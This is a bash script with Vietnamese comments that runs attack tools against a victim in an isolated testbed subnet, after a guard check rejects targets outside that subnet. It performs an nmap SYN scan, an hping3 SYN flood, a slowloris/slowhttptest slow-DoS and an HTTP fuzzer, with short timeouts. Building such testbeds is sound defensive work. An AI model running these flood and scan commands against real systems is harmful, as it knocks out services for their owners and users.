#!/usr/bin/env bash
# Chế độ A: chạy công cụ tấn công thật trong namespace attacker, chỉ nhắm đích
# trong subnet testbed. MỌI đích phải qua guard trước; guard từ chối đích ngoài
# subnet khai báo. Đây là kiểm thử bảo mật trong mạng cô lập của chính nhóm.
#
# Cần: nmap, hping3, slowloris (hoặc slowhttptest), python3 cho fuzzer. Cần
# CAP_NET_ADMIN cho hping3 raw SYN. Nếu thiếu công cụ/quyền, script bỏ qua bước
# đó và ghi log, không dừng toàn bộ.
set -u

TESTBED_CIDR="${TESTBED_CIDR:-10.77.1.0/24}"
VICTIM="${VICTIM:-10.77.1.2}"
PY="${PYTHON:-python3}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$HERE/../../.." && pwd)"
LOG_DIR="${LOG_DIR:-./attack-logs}"
mkdir -p "$LOG_DIR"

guard() {
  # Trả về 0 nếu đích hợp lệ; dừng script nếu không.
  PYTHONPATH="$REPO_ROOT" "$PY" -m simulator.attack_testbed.guard --cidr "$TESTBED_CIDR" "$1"
}

echo "[guard] kiem dich $VICTIM trong $TESTBED_CIDR"
if ! guard "$VICTIM"; then
  echo "REFUSED: dich $VICTIM ngoai subnet testbed $TESTBED_CIDR; dung." >&2
  exit 2
fi

have() { command -v "$1" >/dev/null 2>&1; }

# 1) Quét cổng (nmap SYN scan toan bo + version nhe).
if have nmap; then
  echo "[scan] nmap -sS $VICTIM"
  nmap -sS -T4 -p 1-1024 "$VICTIM" >"$LOG_DIR/nmap.log" 2>&1 || echo "nmap loi (co the thieu quyen SYN)"
else
  echo "[scan] bo qua: thieu nmap"
fi

# 2) DoS: hping3 SYN flood (can quyen raw). Dung sau thoi gian ngan.
if have hping3; then
  echo "[dos] hping3 SYN flood $VICTIM:80 trong 15s"
  timeout 15 hping3 -S -p 80 --flood "$VICTIM" >"$LOG_DIR/hping3.log" 2>&1 || echo "hping3 ket thuc/loi"
else
  echo "[dos] bo qua: thieu hping3"
fi

# 3) DoS cham: slowloris.
if have slowhttptest; then
  echo "[slow] slowhttptest toi $VICTIM:80"
  timeout 30 slowhttptest -c 500 -H -i 10 -r 50 -u "http://$VICTIM/" >"$LOG_DIR/slow.log" 2>&1 || echo "slowhttptest ket thuc"
elif have slowloris; then
  timeout 30 slowloris "$VICTIM" >"$LOG_DIR/slow.log" 2>&1 || echo "slowloris ket thuc"
else
  echo "[slow] bo qua: thieu slowhttptest/slowloris"
fi

# 4) Fuzz HTTP don gian (python, da qua guard).
echo "[fuzz] http fuzzer toi $VICTIM:80"
TESTBED_CIDR="$TESTBED_CIDR" PYTHONPATH="$REPO_ROOT" "$PY" "$HERE/http_fuzzer.py" \
  --target "$VICTIM" --port 80 --requests 300 --cidr "$TESTBED_CIDR" \
  >"$LOG_DIR/fuzz.log" 2>&1 || echo "fuzzer ket thuc/loi"

echo "[done] log o $LOG_DIR"
